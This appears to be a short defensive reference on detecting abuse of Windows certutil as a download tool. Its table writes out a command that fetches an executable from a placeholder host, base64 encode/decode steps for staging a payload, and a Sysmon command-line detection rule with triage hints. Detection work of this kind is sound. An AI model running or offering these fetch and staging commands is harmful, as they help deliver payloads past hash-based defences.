certutil is a signed Microsoft binary whose URL-cache and decode verbs make it a general-purpose download client; detection belongs on the command line, not on the file hash.

| verb | invocation | notes |
|---|---|---|
| fetch | `certutil -urlcache -split -f https://host/p.exe C:\p.exe` | HTTP(S) download through the certificate utility |
| alias | `certutil -URLCache -f <url> <out>` | same code path, different casing |
| decode | `certutil -decode in.b64 out.bin` | base64 to binary, no network required |
| encode | `certutil -encode in.bin out.b64` | the reverse, used to stage a payload for transit |
| hash | `certutil -hashfile <file> SHA256` | routine certificate administration, common and benign |
| verify | `certutil -verifyctl` | certificate verification, which also touches the URL cache |
| detect | Sysmon event ID 1 where `CommandLine` matches `urlcache` or `-decode` with an `http` scheme | command-line detection |
| triage | parent process (Office, `wmic`, a scripting host) plus a remote scheme | the discriminator against normal CA work |

Gotchas: alerting on the binary name alone drowns in noise on any host with an internal CA, where `certutil -hashfile` and `-verifyctl` run routinely; scope the rule to a remote URL in the same command line. `-f` forces the fetch past an existing cache entry, so its presence is a strong signal but its absence does not clear the command.
